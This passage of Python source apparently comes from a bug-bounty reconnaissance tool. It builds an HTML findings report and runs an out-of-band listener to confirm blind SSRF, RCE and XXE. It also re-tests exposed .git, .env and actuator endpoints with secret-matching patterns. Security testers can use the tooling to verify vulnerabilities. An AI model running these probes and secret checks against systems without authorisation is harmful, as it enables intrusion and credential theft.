        exp = f.get("exploit") or {}
        blob = esc(" ".join(str(x) for x in [title, url, ev, cat, sev]).lower())

        exp_html = ""
        if exp:
            steps = "".join(f"<li>{esc(s)}</li>" for s in exp.get("steps", []))
            pocf = (f'<div class="kv">📎 PoC file <code>{esc(f.get("poc_file",""))}</code></div>'
                    if f.get("poc_file") else "")
            exp_html = (
                f'<div class="exp"><span class="verdict">'
                f'{esc(VERDICT_LABEL.get(exp.get("verdict",""),""))}</span> '
                f'{esc(exp.get("impact",""))}'
                f'{f"<ol>{steps}</ol>" if steps else ""}{pocf}</div>')

        fw = f.get("framework") or {}
        fw_tags = "".join(f'<span class="fw">{esc(v)}</span>'
                          for v in [fw.get("mitre"), fw.get("owasp"), fw.get("wstg")]
                          if v and v != "—")
        body = "".join([
            f'<div class="target">{esc(url)}'
            f'<button class="copy" data-copy="{esc(url)}">copy</button></div>' if url else "",
            f'<pre class="ev">{esc(ev[:800])}</pre>' if ev else "",
            (f'<div class="code"><pre>{esc(cmd)}</pre>'
             f'<button class="copy" data-copy="{esc(cmd)}">copy</button></div>') if cmd else "",
            exp_html,
            f'<div class="kv"><b>Fix</b> {esc(rem)}</div>' if rem else "",
            f'<div class="fwrow">{fw_tags}</div>' if fw_tags else "",
        ])

        cards.append(
            f'<details class="card" data-sev="{esc(sev)}" data-blob="{blob}" open>'
            f'<summary><span class="pill" style="background:{C.get(sev,"#888")}">{esc(sev)}</span>'
            f'<span class="ctitle">{esc(title)}</span>'
            f'{f"<span class=cat>{esc(cat)}</span>" if cat else ""}'
            f'<span class="idx">#{i}</span></summary>'
            f'<div class="cbody">{body}</div></details>')

    # ── recon sections (collapsible) ───────────────────────────────────────────
    sections = []

    if result.waf_detected:
        rows = []
        for host, waf in result.waf_detected.items():
            if waf.get("vendor"):
                tips = "".join(f"<li>{esc(t)}</li>" for t in waf.get("bypass_tips", [])[:3])
                rows.append(f'<div class="kv"><code>{esc(host)}</code> → '
                            f'<b>{esc(waf["vendor"])}</b> '
                            f'<span class="muted">(conf {esc(waf.get("confidence",""))})</span>'
                            f'{f"<ul>{tips}</ul>" if tips else ""}</div>')
        if rows:
            sections.append(("🛡️ WAF detection", "".join(rows)))

    if result.live_hosts:
        rows = ['<table><tr><th>URL</th><th>Status</th><th>Server</th></tr>']
        for h in result.live_hosts:
            rows.append(f'<tr><td><a href="{esc(h["url"])}" target="_blank" rel="noopener">'
                        f'{esc(h["url"])}</a></td><td>{esc(h.get("status","?"))}</td>'
                        f'<td><code>{esc(h.get("server","?"))}</code></td></tr>')
        rows.append("</table>")
        sections.append((f"🌐 Live hosts ({len(result.live_hosts)})", "".join(rows)))

    if result.technologies:
        rows = []
        for host, techs in result.technologies.items():
            chips = "".join(f'<span class="tech">{esc(t)}</span>' for t in techs)
            rows.append(f'<div class="kv"><code>{esc(host)}</code> {chips}</div>')
        sections.append(("🧬 Technologies", "".join(rows)))

    if result.subdomains:
        shown = result.subdomains[:300]
        chips = "".join(f'<span class="sub">{esc(s)}</span>' for s in shown)
        extra = (f'<div class="muted">… and {len(result.subdomains)-300} more</div>'
                 if len(result.subdomains) > 300 else "")
        sections.append((f"🔎 Subdomains ({len(result.subdomains)})",
                         f'<div class="subwrap">{chips}</div>{extra}'))

    if result.parameters:
        params = " ".join(result.parameters[:200])
        sections.append((f"🧩 Mined parameters ({len(result.parameters)})",
                         f'<div class="code"><pre>{esc(params)}</pre>'
                         f'<button class="copy" data-copy="{esc(params)}">copy</button></div>'
                         f'<div class="muted">Feed to ffuf / Arjun / param-miner as a wordlist.</div>'))

    if result.ai_plan:
        sections.append(("🤖 AI attack plan",
                         f'<pre class="plan">{esc(result.ai_plan)}</pre>'))

    if result.ai_analysis:
        sections.append(("🧠 AI deep analysis — gaps & final review",
                         f'<pre class="plan">{esc(result.ai_analysis)}</pre>'))

    sections_html = "".join(
        f'<details class="sec"><summary>{t}</summary><div class="secbody">{h}</div></details>'
        for t, h in sections)

    findings_html = ("".join(cards) if cards
                     else '<div class="empty">✅ No findings surfaced in this run.</div>')

    doc = f"""<!doctype html><html lang="en"><head><meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1">
<title>Recon · {esc(result.target)}</title>
<style>
*{{box-sizing:border-box}}
:root{{
  --bg:#0b0e14; --bg2:#121722; --card:#151b27; --line:#232c3d; --ink:#e7ecf3;
  --mut:#8b95a7; --accent:#6ea8fe; --mono:ui-monospace,SFMono-Regular,Menlo,monospace;
}}
@media(prefers-color-scheme:light){{:root{{
  --bg:#f4f6fb; --bg2:#fff; --card:#fff; --line:#e3e8f0; --ink:#1b2230; --mut:#5b667a;
}}}}
html{{scroll-behavior:smooth}}
body{{margin:0;font:15px/1.6 -apple-system,BlinkMacSystemFont,"Segoe UI",Roboto,sans-serif;
  background:var(--bg);color:var(--ink);-webkit-font-smoothing:antialiased}}
a{{color:var(--accent);text-decoration:none}}a:hover{{text-decoration:underline}}
.wrap{{max-width:1120px;margin:0 auto;padding:0 20px}}
header{{background:linear-gradient(135deg,#1a2234,#0b0e14);border-bottom:1px solid var(--line);
  padding:30px 0 26px}}
@media(prefers-color-scheme:light){{header{{background:linear-gradient(135deg,#eaf0fb,#fff)}}}}
.brand{{font-size:12px;letter-spacing:.14em;text-transform:uppercase;color:var(--accent);font-weight:700}}
h1{{margin:6px 0 4px;font-size:27px;letter-spacing:-.02em;word-break:break-all}}
.meta{{color:var(--mut);font-size:13px}}
.hero{{display:flex;gap:28px;align-items:center;flex-wrap:wrap;margin-top:22px}}
.donut-num{{fill:var(--ink);font:700 30px var(--mono)}}
.donut-lab{{fill:var(--mut);font:11px sans-serif;letter-spacing:.08em}}
.legend{{display:flex;flex-direction:column;gap:6px}}
.leg{{display:flex;align-items:center;gap:9px;background:none;border:1px solid transparent;
  color:var(--ink);font:inherit;font-size:13.5px;padding:3px 10px;border-radius:8px;cursor:pointer;
  width:180px;text-align:left;transition:.15s}}
.leg:hover{{background:var(--card)}}
.leg.off{{opacity:.32}}
.leg .dot{{width:11px;height:11px;border-radius:3px;flex:none}}
.leg b{{margin-left:auto;font-variant-numeric:tabular-nums}}
.tiles{{display:grid;grid-template-columns:repeat(auto-fit,minmax(120px,1fr));gap:12px;flex:1;min-width:280px}}
.tile{{background:var(--card);border:1px solid var(--line);border-radius:12px;padding:14px 16px}}
.tile-n{{font:700 25px var(--mono)}}
.tile-l{{color:var(--mut);font-size:12.5px;margin-top:2px}}
.toolbar{{position:sticky;top:0;z-index:5;display:flex;gap:10px;flex-wrap:wrap;align-items:center;
  background:var(--bg2);border:1px solid var(--line);border-radius:12px;padding:10px 12px;margin:22px 0 14px}}
.search{{flex:1;min-width:200px;background:var(--bg);border:1px solid var(--line);color:var(--ink);
  border-radius:8px;padding:8px 12px;font:inherit}}
.search:focus{{outline:2px solid var(--accent);outline-offset:-1px}}
.btn{{background:var(--card);border:1px solid var(--line);color:var(--ink);border-radius:8px;
  padding:8px 12px;cursor:pointer;font:inherit;font-size:13px}}
.btn:hover{{border-color:var(--accent)}}
.count{{color:var(--mut);font-size:13px;margin-left:auto}}
.card{{background:var(--card);border:1px solid var(--line);border-left:4px solid #888;
  border-radius:10px;margin:10px 0;overflow:hidden}}
.card[data-sev=Critical]{{border-left-color:{C['Critical']}}}
.card[data-sev=High]{{border-left-color:{C['High']}}}
.card[data-sev=Medium]{{border-left-color:{C['Medium']}}}
.card[data-sev=Low]{{border-left-color:{C['Low']}}}
.card[data-sev=Info]{{border-left-color:{C['Info']}}}
.card.hide{{display:none}}
summary{{list-style:none;cursor:pointer;display:flex;gap:10px;align-items:center;padding:13px 16px;
  user-select:none}}
summary::-webkit-details-marker{{display:none}}
.pill{{color:#0b0e14;border-radius:5px;padding:2px 9px;font-size:11px;font-weight:800;flex:none;
  text-transform:uppercase;letter-spacing:.04em}}
.ctitle{{font-weight:600;font-size:15.5px}}
.cat{{color:var(--mut);font-size:11.5px;border:1px solid var(--line);border-radius:20px;padding:1px 9px}}
.idx{{margin-left:auto;color:var(--mut);font:12px var(--mono)}}
.cbody{{padding:0 16px 16px;border-top:1px solid var(--line)}}
.target{{color:var(--accent);font:13px var(--mono);word-break:break-all;margin:12px 0 4px;
  display:flex;gap:8px;align-items:center}}
pre{{background:var(--bg);border:1px solid var(--line);border-radius:8px;padding:11px 13px;
  overflow:auto;font:12.5px var(--mono);white-space:pre-wrap;word-break:break-word;margin:8px 0}}
.code{{position:relative}}.code pre{{color:#9ae6b4}}
.copy{{background:var(--bg2);border:1px solid var(--line);color:var(--mut);border-radius:6px;
  padding:2px 9px;font-size:11px;cursor:pointer;flex:none}}
.code .copy{{position:absolute;top:14px;right:8px}}
.copy:hover{{color:var(--ink);border-color:var(--accent)}}
.exp{{margin:10px 0;padding:11px 13px;border-left:3px solid {C['Critical']};
  background:rgba(255,77,109,.07);border-radius:8px;font-size:13.5px}}
.verdict{{font-weight:700;color:{C['High']}}}
.exp ol{{margin:7px 0 0;padding-left:20px}}.exp li{{margin:3px 0}}
.kv{{margin:8px 0;font-size:13.5px;color:var(--ink)}}.kv b{{color:var(--mut);margin-right:6px}}
.fwrow{{margin-top:10px;display:flex;gap:6px;flex-wrap:wrap}}
.fw{{font:11px var(--mono);color:var(--mut);background:var(--bg);border:1px solid var(--line);
  border-radius:6px;padding:2px 8px}}
.kv code,.kv ul{{font-size:12.5px}}
.muted{{color:var(--mut);font-size:12.5px;margin-top:6px}}
.empty{{text-align:center;color:var(--mut);padding:50px;background:var(--card);
  border:1px solid var(--line);border-radius:12px}}
h2{{font-size:15px;margin:30px 0 4px;color:var(--mut);letter-spacing:.06em;text-transform:uppercase}}
.sec{{background:var(--card);border:1px solid var(--line);border-radius:10px;margin:10px 0}}
.sec>summary{{font-weight:600}}
.secbody{{padding:4px 16px 16px;border-top:1px solid var(--line)}}
table{{width:100%;border-collapse:collapse;font-size:13px;margin-top:10px}}
th,td{{text-align:left;padding:7px 10px;border-bottom:1px solid var(--line)}}
th{{color:var(--mut);font-weight:600;font-size:12px}}
td code{{font-size:12px}}
.tech,.sub{{display:inline-block;background:var(--bg);border:1px solid var(--line);border-radius:6px;
  padding:2px 8px;margin:3px 4px 0 0;font:12px var(--mono)}}
.sub{{color:var(--mut)}}.subwrap{{margin-top:10px;max-height:340px;overflow:auto}}
.plan{{color:var(--ink);line-height:1.7}}
footer{{color:var(--mut);font-size:12px;padding:30px 0;text-align:center}}
</style></head><body>
<header><div class="wrap">
  <div class="brand">Bug Bounty Recon</div>
  <h1>{esc(result.target)}</h1>
  <div class="meta">Generated {esc(result.timestamp)} · bounty_recon.py v{VERSION} ·
    {total} findings · {len(result.subdomains)} subdomains · {len(result.live_hosts)} live hosts</div>
  <div class="hero">
    {donut}
    <div class="legend">{legend}</div>
    <div class="tiles">{tiles}</div>
  </div>
</div></header>
<div class="wrap">
  <div class="toolbar">
    <input class="search" id="q" placeholder="🔍 Filter findings by text, host, category…" autocomplete="off">
    <button class="btn" id="exp">Expand all</button>
    <button class="btn" id="col">Collapse all</button>
    <span class="count" id="cnt"></span>
  </div>
  <h2>Findings</h2>
  <div id="findings">{findings_html}</div>
  {f'<h2>Recon detail</h2>{sections_html}' if sections_html else ''}
</div>
<footer>Read-only unless run with an active profile · authorised targets only · bounty_recon.py v{VERSION}</footer>
<script>
const off=new Set(),q=document.getElementById('q'),cnt=document.getElementById('cnt');
const cards=[...document.querySelectorAll('.card')];
function apply(){{
  const t=q.value.trim().toLowerCase();let n=0;
  cards.forEach(c=>{{
    const okS=!off.has(c.dataset.sev);
    const okT=!t||(c.dataset.blob||'').includes(t);
    const show=okS&&okT;c.classList.toggle('hide',!show);if(show)n++;
  }});
  cnt.textContent=n+' / '+cards.length+' shown';
}}
document.querySelectorAll('.leg').forEach(b=>b.addEventListener('click',()=>{{
  const s=b.dataset.sev;off.has(s)?off.delete(s):off.add(s);b.classList.toggle('off');apply();
}}));
q.addEventListener('input',apply);
document.getElementById('exp').onclick=()=>cards.forEach(c=>!c.classList.contains('hide')&&(c.open=true));
document.getElementById('col').onclick=()=>cards.forEach(c=>c.open=false);
document.addEventListener('click',e=>{{
  const b=e.target.closest('.copy');if(!b)return;e.preventDefault();
  navigator.clipboard.writeText(b.dataset.copy).then(()=>{{
    const o=b.textContent;b.textContent='✓ copied';setTimeout(()=>b.textContent=o,1200);
  }});
}});
apply();
</script>
</body></html>"""
    out_path.write_text(doc, encoding="utf-8")

# ══════════════════════════════════════════════════════════════════════════════
#  OOB LISTENER — own an interactsh session so blind SSRF/RCE/XXE can be CONFIRMED
#  by the scanner itself (it controls the OAST domain and polls the interactions).
# ══════════════════════════════════════════════════════════════════════════════
class OOBListener:
    def __init__(self):
        self.proc = None
        self.domain = ""
        self.logfile = ""
        self.enabled = False
        self._cache = ""

    def start(self) -> bool:
        exe = shutil.which("interactsh-client")
        if not exe:
            return False
        self.logfile = os.path.join(tempfile.gettempdir(), f"bbrecon_oast_{os.getpid()}.jsonl")
        try:
            self.proc = subprocess.Popen([exe, "-json", "-o", self.logfile, "-v"],
                                         stdout=subprocess.PIPE, stderr=subprocess.STDOUT, text=True)
        except Exception:
            return False
        import time as _t
        t0 = _t.time()
        while _t.time() - t0 < 25:
            if self.proc.poll() is not None:
                break
            line = self.proc.stdout.readline()
            if not line:
                continue
            m = re.search(r"([a-z0-9]+\.oast\.[a-z]+)", line)
            if m:
                self.domain = m.group(1)
                self.enabled = True
                import threading
                threading.Thread(target=self._drain, daemon=True).start()
                return True
        return False

    def _drain(self):
        try:
            for _ in self.proc.stdout:
                pass
        except Exception:
            pass

    def settle(self, seconds: int = 12):
        """Give late callbacks time to arrive, then snapshot the interaction log."""
        import time as _t
        _t.sleep(max(0, seconds))
        try:
            with open(self.logfile, "r", errors="replace") as fh:
                self._cache = fh.read()
        except Exception:
            self._cache = ""

    def hit(self, token: str) -> bool:
        return bool(token) and token in self._cache

    def stop(self):
        try:
            if self.proc:
                self.proc.terminate()
        except Exception:
            pass


OOB = OOBListener()


def _looks_like_login(body: str) -> bool:
    b = (body or "")[:6000].lower()
    return ('type="password"' in b or "type='password'" in b
            or ("sign in" in b and "<form" in b) or ("log in" in b and "<form" in b))


def _confirm_access_bypass(f: dict):
    """Follow a 403→3xx 'bypass candidate' and decide if it really reaches
    protected content. Returns (status, method, note)."""
    url = f.get("url") or ""
    title = (f.get("title") or "").lower()
    if "200 content" in title or "(200" in title:
        return ("confirmed", "content", "variant served HTTP 200 with distinct content (confirmed twice at detection)")
    if not url.startswith("http"):
        return ("review", "needs-manual", "confirm by hand")
    try:
        st, h, b = http_get(url, follow=True, timeout=10)
    except Exception as e:
        return ("review", "needs-manual", f"could not auto-follow ({e.__class__.__name__}) — check by hand")
    body = (b or b"").decode("utf-8", "replace")
    if st in (401, 403):
        return ("rejected", "redirect-dead", f"following the flip lands on {st} again — not a real bypass (just path normalisation)")
    if st == 404:
        return ("rejected", "redirect-dead", "following the flip lands on 404 — no protected content reached")
    if _looks_like_login(body):
        return ("rejected", "login", "following the flip lands on a login page — not a bypass")
    if 200 <= st < 300 and len(body) > 300:
        # SPA / Next.js catch-all returns 200 + the index for almost any path, so a
        # bare 200 is NOT a bypass. Compare to the site root: only DISTINCT content
        # counts as actually reaching something protected.
        try:
            u = urlparse(url)
            _, _, rb = http_get(f"{u.scheme}://{u.netloc}/", follow=True, timeout=8)
            root = (rb or b"").decode("utf-8", "replace")
        except Exception:
            root = ""
        if root and abs(len(body) - len(root)) < max(256, int(len(root) * 0.10)):
            return ("rejected", "spa-catchall",
                    f"flip returns 200 but the body matches the site root ({len(body)}B≈{len(root)}B) — SPA/edge catch-all, not a bypass")
        return ("confirmed", "reached-200",
                f"following the flip reaches HTTP {st} with content distinct from the site root ({len(body)}B) — ACL bypass serving protected content")
    return ("rejected", "no-content", f"flip leads to HTTP {st} with no real content — normalisation redirect, not a bypass")


# ══════════════════════════════════════════════════════════════════════════════
#  VERIFICATION — actively re-test each finding and decide if it is genuinely
#  present / legit, so you report only confirmed findings. "Untested = unused."
# ══════════════════════════════════════════════════════════════════════════════
# Categories whose detector already ACTIVELY confirmed the bug at find time:
# trust that confirmation (the exploitation verdict carries it).
VERIFY_SELF_CONFIRM = {"sqli", "rce", "lfi", "nosqli", "xpath-injection", "ldap-injection",
                       "crlf", "open-redirect", "ssrf", "dns-takeover", "xxe", "ssti", "cache-poison"}
# Categories that describe something EXPOSED or GRABBED — re-fetch and prove the
# sensitive content is really served (not a login redirect, soft-404, or placeholder).
VERIFY_FETCH_CATS = {"exposure", "exposed-credential", "actuator", "js-secrets", "github", "cve-fingerprint"}
_LOGIN_REDIRECT_RE = re.compile(r"/(login|signin|sign-in|sso|oauth|auth|account/login|session/new|adfs|idp)", re.I)
_SECRET_PLACEHOLDER_RE = re.compile(r"(example|xxxx+|your[_-]?key|changeme|placeholder|dummy|sample|test[_-]?key|redacted|<[^>]+>|\*{4,}|\.{6,})", re.I)


def _refetch_classify(url: str):
    """Re-GET a URL and classify reachability. Returns (status, body_text, reachable, reason)."""
    try:
        st, h, b = http_get(url, follow=False, timeout=10)
    except Exception as e:
        return (0, "", False, f"re-fetch failed ({e.__class__.__name__})")
    loc = norm_headers(h).get("location", "")
    body = (b or b"").decode("utf-8", "replace")
    if st in (301, 302, 303, 307, 308) and _LOGIN_REDIRECT_RE.search(loc):
        return (st, body, False, f"redirects to auth ({st}→{loc[:50]}) — not public")
    if st in (401, 403):
        return (st, body, False, f"access-controlled now ({st}) — not open")
    if st == 404:
        return (st, body, False, "now 404 — transient / removed")
    if st == 0:
        return (st, body, False, "no response")
    if st >= 500:
        return (st, body, False, f"server error {st} — inconclusive")
    return (st, body, (200 <= st < 300), "reachable" if 200 <= st < 300 else f"status {st}")


# Info/hardening classes that are not reportable standalone → noise under --verified-only.
VERIFY_INFO_NOISE = {"headers", "cookies", "tls", "dns-sec", "waf", "idn",
                     "nuclei", "outdated-lib", "cors", "s3"}


def verify_finding(f: dict, domain: str):
    """Return (status, method, note).
    status ∈ {'confirmed', 'review', 'rejected'}:
      confirmed — machine-proved, report now;
      review    — a genuine lead that needs a manual / OOB check, then report;
      rejected  — info / hardening / speculative / dead — not worth reporting."""
    cat = (f.get("category") or "").lower()
    exp = f.get("exploit") or {}
    verdict = exp.get("verdict")
    sev = f.get("severity", "Info")
    url = f.get("url") or f.get("host") or ""

    # detector already said "not reportable alone" → noise
    if verdict == "no":
        return ("rejected", "verdict", "detector marked it not reportable on its own")

    # ANY finding carrying an OOB token: a real callback to OUR listener is machine-proof.
    # Covers blind SSRF / RCE (command-injection battery) / XXE uniformly — zero-FP.
    token = f.get("oob_token")
    if token and OOB.enabled:
        if OOB.hit(token):
            return ("confirmed", "oob-callback",
                    f"our OAST listener received a callback for token {token} — {cat.upper()} confirmed out-of-band")
        if cat in ("ssrf", "rce", "xxe", "cmdi"):
            return ("rejected", "no-oob",
                    "no callback reached our OAST listener — blind-only, treat as not exploitable")

    # SSRF without our own listener: fall back to detector verdict / manual OOB
    if cat == "ssrf":
        if verdict == "yes":
            return ("confirmed", "detector-confirmed", "actively confirmed at detection")
        return ("review", "needs-oob", "OOB probe dispatched — check your interactsh/OAST listener for the token")

    # access-control bypass: follow the flip and prove it reaches protected content
    if cat == "access-bypass":
        return _confirm_access_bypass(f)

    # 1) other self-confirming active detectors
    if cat in VERIFY_SELF_CONFIRM:
        if verdict == "yes":
            return ("confirmed", "detector-confirmed", "actively confirmed at detection")
        return ("review", "needs-manual", "real lead — confirm by hand before reporting")

    # 2) exposed / grabbed resources → re-fetch and prove the content
    if cat in VERIFY_FETCH_CATS and isinstance(url, str) and url.startswith("http"):
        st, body, reachable, reason = _refetch_classify(url)
        if not reachable:
            return ("rejected", "unreachable", reason)
        path = urlparse(url).path.lower()
        if ".git" in path:
            if body.startswith("ref:") or re.search(r"ref:\s*refs/", body):
                return ("confirmed", "content", "live .git exposed (HEAD is a real git ref)")
            try:
                base = url.split("/.git", 1)[0]
                _, _, hb = http_get(base + "/.git/HEAD", timeout=8)
                if hb.decode("utf-8", "replace").startswith("ref:"):
                    return ("confirmed", "content", ".git/HEAD is a real git ref")
            except Exception:
                pass
            return ("rejected", "soft-200", "200 but not a real git repo (looks like HTML)")
        try:
            secrets = scan_body_secrets(url, body.encode("utf-8", "replace"))
        except Exception:
            secrets = []
        secrets = [s for s in secrets if not _SECRET_PLACEHOLDER_RE.search(s.get("evidence", ""))]
        if secrets:
            return ("confirmed", "content", f"{len(secrets)} live secret pattern(s) in the served body")
        if "actuator" in path or cat == "actuator":
            if re.search(r'"(password|secret|key|token|propertySources|activeProfiles|credentials)"', body, re.I):
                return ("confirmed", "content", "actuator endpoint serves config / secret keys")
            return ("review", "reachable", "actuator path reachable — inspect it by hand for leaked config")
        if ".env" in path:
            if re.search(r"^[A-Z0-9_]{3,}\s*=\s*\S", body, re.M) and not _SECRET_PLACEHOLDER_RE.search(body):
                return ("confirmed", "content", "served .env has real KEY=VALUE entries")
            return ("rejected", "soft-200", ".env path reachable but body is not a real env file")
        if cat == "cve-fingerprint":
            return ("review", "fingerprint", "product fingerprinted — confirm the exact version / run the PoC")
        if cat in ("exposed-credential", "js-secrets"):
            return ("review", "re-check", "secret seen at scan time but not re-matched live — verify by hand (may be masked)")
        return ("review", "reachable", "sensitive resource reachable — confirm the impact by hand")

    # 3) everything else
    if cat == "cve-feed":
        m = re.search(r"(?i)CVE-\d{4}-\d+", f.get("title") or "")
        cid = m.group(0).upper() if m else ""
        if _CVE_NUCLEI_RAN and cid and cid in _CVE_NUCLEI_HITS:
            return ("confirmed", "nuclei",
                    f"nuclei fired the {cid} template against the live target — vulnerable")
        if _CVE_NUCLEI_RAN:
            return ("rejected", "nuclei-miss",
                    f"auto-tested with nuclei — no template matched {cid or 'this CVE'} on the "
                    "target → not present / not this version")
        return ("rejected", "speculative", "tech-name CVE match only — not version-confirmed; don't report as-is")
    if cat == "access-bypass":
        return ("review", "needs-manual", "ACL/403-bypass candidate — confirm the protected function is actually reached")
    if cat in VERIFY_INFO_NOISE and sev in ("Info", "Low"):
        return ("rejected", "info", "hardening / informational — not reportable standalone")
    if verdict == "yes":
        return ("confirmed", "verdict", "exploitation verdict = confirmed")
    if verdict == "manual":
        return ("review", "needs-manual", "needs manual confirmation before reporting")
    return ("rejected", "not-verified", "no signal that this is genuinely exploitable")


def run_verification(findings: list, domain: str) -> list:
    """Verify every finding in place: sets f['verified'] (confirmed-only) and
    f['verify'] = {status, method, note}."""
    total = len(findings)
    if OOB.enabled and any(f.get("oob_token") for f in findings):
        ui.progress("waiting for OOB callbacks to settle on the OAST listener…")
        OOB.settle(12)
    # v5.9.1: actually TEST cve-feed leads with nuclei; keep only real hits.
    global _CVE_NUCLEI_HITS, _CVE_NUCLEI_RAN
    cve_ids = []
    for f in findings:
        if (f.get("category") or "").lower() == "cve-feed":
            m = re.search(r"(?i)CVE-\d{4}-\d+", f.get("title") or "")
            if m:
                cve_ids.append(m.group(0).upper())
    if cve_ids:
        ui.progress(f"auto-testing {len(set(cve_ids))} CVE lead(s) with nuclei templates…")
        try:
            _CVE_NUCLEI_HITS = confirm_cves_with_nuclei(f"https://{domain}", cve_ids)
        except Exception:
            _CVE_NUCLEI_HITS = set()
        _CVE_NUCLEI_RAN = True
    for i, f in enumerate(findings, 1):
        ui.progress(f"verifying {i}/{total}: {(f.get('title') or f.get('category') or '')[:48]}")
        try:
            status, method, note = verify_finding(f, domain)
        except Exception as e:
            status, method, note = ("review", "error", f"verify error ({e.__class__.__name__}) — check by hand")
        f["verify"] = {"status": status, "method": method, "note": note}
        f["verified"] = (status == "confirmed")
    nc = sum(1 for f in findings if f["verify"]["status"] == "confirmed")
    nr = sum(1 for f in findings if f["verify"]["status"] == "review")
    nx = total - nc - nr
    ui._clear_status()
    RAW.print(f"  [bold]Verification:[/bold] [green]{nc} confirmed[/green], "
              f"[yellow]{nr} to review[/yellow], [dim]{nx} noise[/dim]"
              if HAS_RICH else f"  Verification: {nc} confirmed, {nr} to review, {nx} noise")
    return findings


def print_finding(f: dict):
    sev = f.get("severity","Info"); em = SEV_EMOJI.get(sev,"⚪")
    t   = f.get("title") or f.get("detail") or f.get("header","")
    url = f.get("url") or f.get("host","")
    ev  = (f.get("evidence") or f.get("snippet") or "")[:100]
    exp = f.get("exploit") or {}
    vlabel = VERDICT_LABEL.get(exp.get("verdict",""), "")
    # Show the "how to verify / exploit" steps in the terminal for anything worth
    # chasing (confirmed or needs-manual-proof). Skip the rejected 'no' verdicts.
    steps = exp.get("steps", []) if exp.get("verdict") in ("yes", "manual") else []
    fw = f.get("framework") or {}
    fw_line = ""
    if fw and (fw.get("mitre","—") != "—" or fw.get("owasp","—") != "—"):
        parts = [p for p in [fw.get("mitre"), fw.get("owasp"), fw.get("wstg")] if p and p != "—"]
        fw_line = " · ".join(parts)
    col = {"Critical":"red","High":"yellow","Medium":"bright_yellow",
           "Low":"cyan","Info":"dim"}.get(sev,"white")
    vr = f.get("verify")
    vr_line = ""
    if vr is not None:
        status = vr.get("status", "review")
        if status == "confirmed":
            vr_line = (f"[bold green]✓ CONFIRMED[/bold green] [dim]({vr.get('method')})[/dim] — {vr.get('note')}"
                       if HAS_RICH else f"✓ CONFIRMED ({vr.get('method')}) — {vr.get('note')}")
        elif status == "review":
            vr_line = (f"[bold yellow]⚠ NEEDS REVIEW[/bold yellow] [dim]({vr.get('method')})[/dim] — {vr.get('note')}"
                       if HAS_RICH else f"⚠ NEEDS REVIEW ({vr.get('method')}) — {vr.get('note')}")
        else:
            vr_line = (f"[dim]✗ noise ({vr.get('method')}) — {vr.get('note')}[/dim]"
                       if HAS_RICH else f"✗ noise ({vr.get('method')}) — {vr.get('note')}")
    if HAS_RICH:
        RAW.print(f"  {em} [bold {col}]{sev}[/bold {col}] {t}")
        if url: RAW.print(f"     [cyan]{url}[/cyan]")
        if vr_line: RAW.print(f"     {vr_line}")
        if ev:  RAW.print(f"     [green]{ev}[/green]")
        if vlabel: RAW.print(f"     [magenta]{vlabel}[/magenta] — {exp.get('impact','')}")
        if fw_line: RAW.print(f"     [dim]🗺  {fw_line}[/dim]")
        for s in steps[:4]:
            RAW.print(f"     [yellow]↳[/yellow] {s}")
    else:
        RAW.print(f"  {em} [{sev}] {t}")
        if url: RAW.print(f"     {url}")
        if vr_line: RAW.print(f"     {vr_line}")
        if ev:  RAW.print(f"     {ev}")
        if vlabel: RAW.print(f"     {vlabel} — {exp.get('impact','')}")
        if fw_line: RAW.print(f"     🗺  {fw_line}")
        for s in steps[:4]:
            RAW.print(f"     ↳ {s}")

# ══════════════════════════════════════════════════════════════════════════════
#  AI TRIAGE  (folded in from the former claude_hunter.py + artemis_triage.py)
#  Multi-provider 3-phase triage that runs directly on in-memory findings — no
#  fragile report re-parsing. Providers: Ollama (local/free), Groq, Anthropic.
# ══════════════════════════════════════════════════════════════════════════════
AI_TRIAGE_SYSTEM = (
    "You are a senior bug-bounty triage analyst. Be concise, specific and decisive. "
    "Judge exploitability and real-world impact, not theory. Output ONLY the JSON asked for."
)

def _ai_http_json(url: str, payload: dict, headers: dict, timeout: int = 60):
    import urllib.request as ur
    req = ur.Request(url, data=json.dumps(payload).encode(),
                     headers={"Content-Type": "application/json", **headers}, method="POST")
    with ur.urlopen(req, timeout=timeout) as r:
        return json.loads(r.read())

def ai_ask(prompt: str, provider: str, model: str, system: str = "", max_tokens: int = 2000) -> str:
    try:
        if provider == "ollama":
            msgs = ([{"role":"system","content":system}] if system else []) + [{"role":"user","content":prompt}]
            data = _ai_http_json("http://localhost:11434/api/chat",
                                 {"model":model,"messages":msgs,"stream":False,
                                  "options":{"temperature":0.2,"num_predict":max_tokens}}, {}, 180)
            return data.get("message",{}).get("content","")
        if provider == "groq":
            msgs = ([{"role":"system","content":system}] if system else []) + [{"role":"user","content":prompt}]
            data = _ai_http_json("https://api.groq.com/openai/v1/chat/completions",
                                 {"model":model,"messages":msgs,"max_tokens":max_tokens,"temperature":0.2},
                                 {"Authorization": f"Bearer {os.environ.get('GROQ_API_KEY','')}"}, 90)
            return data["choices"][0]["message"]["content"]
        if provider == "anthropic":
            import anthropic
            client = anthropic.Anthropic()
            msg = client.messages.create(model=model, max_tokens=max_tokens, system=system,
                                         messages=[{"role":"user","content":prompt}])
            return msg.content[0].text
    except Exception as e:
        return f"[ERROR] {provider}: {e}"
    return "[ERROR] no provider"

def ai_detect_provider() -> tuple:
    """Auto-pick: local Ollama → Groq → Anthropic. Returns (provider, model)."""
    try:
        import urllib.request as ur
        with ur.urlopen(ur.Request("http://localhost:11434/api/tags"), timeout=3) as r:
            models = [m["name"] for m in json.loads(r.read()).get("models",[])]
            if models:
                for pref in ["llama3.2","llama3.1","qwen2.5","mistral","gemma2"]:
                    for m in models:
                        if pref in m.lower(): return "ollama", m
                return "ollama", models[0]
    except Exception:
        pass
    if os.environ.get("GROQ_API_KEY"):      return "groq", "llama-3.3-70b-versatile"
    if os.environ.get("ANTHROPIC_API_KEY"): return "anthropic", os.environ.get("ANTHROPIC_MODEL","claude-sonnet-5-5")
    return "none", ""

def ai_parse_json(text: str) -> dict:
    text = re.sub(r'^```(?:json)?\s*\n?', '', text.strip())
    text = re.sub(r'\n?```\s*$', '', text.strip())
    try:
        return json.loads(text)
    except Exception:
        pass
    start = text.find('{')
    if start != -1:
        depth = 0
        for i, ch in enumerate(text[start:], start):
            if ch == '{': depth += 1
            elif ch == '}':
                depth -= 1
                if depth == 0:
                    try: return json.loads(text[start:i+1])
                    except Exception: break
    return {"_raw": text[:400]}

def ai_triage_finding(f: dict, provider: str, model: str) -> dict:
    """3-phase triage (review → validation → severity) on one finding dict."""
    title = f.get("title") or f.get("detail") or "Finding"
